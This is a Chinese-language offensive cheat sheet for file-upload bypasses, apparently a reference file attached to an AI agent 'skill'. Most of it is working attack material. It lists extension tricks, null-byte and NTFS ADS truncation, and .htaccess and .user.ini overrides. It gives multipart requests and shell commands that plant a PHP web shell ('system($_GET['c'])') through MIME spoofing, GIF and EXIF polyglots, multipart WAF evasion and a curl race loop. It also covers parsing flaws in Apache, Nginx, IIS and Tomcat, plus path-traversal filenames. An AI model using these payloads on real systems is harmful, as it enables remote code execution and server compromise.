# 上传绕过完整矩阵

本文件是 [file-upload SKILL.md](../SKILL.md) 的四维绕过速查（后缀/MIME/内容/解析）。

## 1. 后缀绕过

### PHP 同族
```text
.php .phtml .pht .phar .php3 .php4 .php5 .php7 .phps
.PHP .Php .pHP            # 大小写（多数 OS 大小写不敏感但黑名单常小写）
.php.jpg .pphp.php        # 双写 / 多点
.php%00.jpg               # 截断（旧）
.php\x00.jpg              # NULL 截断
.php/                     # 末尾斜杠（Apache module 解析）
.php.                     # 末尾点（Windows 去尾点）
.php::$DATA               # NTFS ADS（Windows IIS）
```

### ASP/ASPX
```text
.asp .aspx .asa .cer .ashx .asmx .asax
.asp;.jpg                 # IIS 6 截断
```

### JSP
```text
.jsp .jspx .jspf .jsw .jsv .jtml
.war (Tomcat 部署)
```

### 配置覆盖
```text
.htaccess                 # Apache
.user.ini                 # PHP-FPM/Nginx
web.config                # IIS
```

## 2. MIME 伪造

应用若只校验 `Content-Type: image/jpeg`：
```
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['c']);?>
```
后缀与 MIME 矛盾，校验松的容器直放。

## 3. 内容校验绕过

### 文件头魔术字节
```text
GIF89a / GIF87a            # GIF（最小）
\x89PNG\r\n\x1a\n          # PNG
\xff\xd8\xff               # JPEG
BM                         # BMP
PK\x03\x04                 # ZIP（DOCX/XLSX 也是 zip）
```

### 图片马（真实图 + shell 追加）
```bash
# 拼成一个合法图（过 getimagesize）
cat legit_small.gif shell.php > shell.gif
file shell.gif       # 仍识别为 GIF
# 触发需 LFI 或解析漏洞
```

### exif 伪装
```bash
exiftool -Comment='<?php system($_GET["c"]);?>' legit.jpg
# exif 数据里塞 PHP，应用若显示 exif 注释触发执行
```

### GIF89a 前缀最简
```bash
printf 'GIF89a<?php system($_GET["c"]);?>' > shell.gif
```

## 4. 解析漏洞详解

### Apache mod_php 多后缀
配置 `AddHandler application/x-httpd-php .php` 时，`shell.php.jpg` 因含 `.php` 被当 PHP 执行。

### Nginx + PHP-CGI `cgi.fix_pathinfo=1`
`shell.jpg` 上传成功，访问 `http://t/uploads/shell.jpg/.php`，Nginx 把 `.php` 交给 PHP-CGI，`cgi.fix_pathinfo` 把 `shell.jpg/.php` 当 `shell.jpg` 执行。

### IIS 6.0 分号截断
`shell.asp;.jpg` IIS 6 按分号前 `.asp` 解析。

### IIS 7.0+ fastcgi
同 Nginx `cgi.fix_pathinfo`：`shell.jpg/x.php` 执行。

### Tomcat
- `/manager/text/deploy?path=/x` WAR 部署（需 manager 凭据）
- PUT 方法 + `shell.jsp/`（某些版本 path 末尾斜杠绕过）

## 5. 文件名注入

```
../shell.php              # 路径穿越写到 webroot
../../var/www/html/x.php
..\shell.php              # Windows 反斜杠
shell.php%00.jpg          # 截断文件名
```

## 6. multipart 陷阱

某些 WAF 只检第一段：
```
------boundary
Content-Disposition: form-data; name="file"; filename="legit.jpg"
Content-Type: image/jpeg

<legit image>
------boundary
Content-Disposition: form-data; name="file"; filename="shell.php"

<?php system($_GET['c']);?>
------boundary--
```
后端若取最后一个 file，shell 上传，WAF 只看了第一段。

## 7. 竞态条件

```bash
# 上传 shell.php + 同时不断访问
while true; do curl http://t/uploads/shell.php; done &
while true; do curl -F "file=@shell.php" http://t/upload; done
# 在校验与删除窗口期命中
```

部分应用"先存后校验再删"，存在 TOCTOU 窗口。
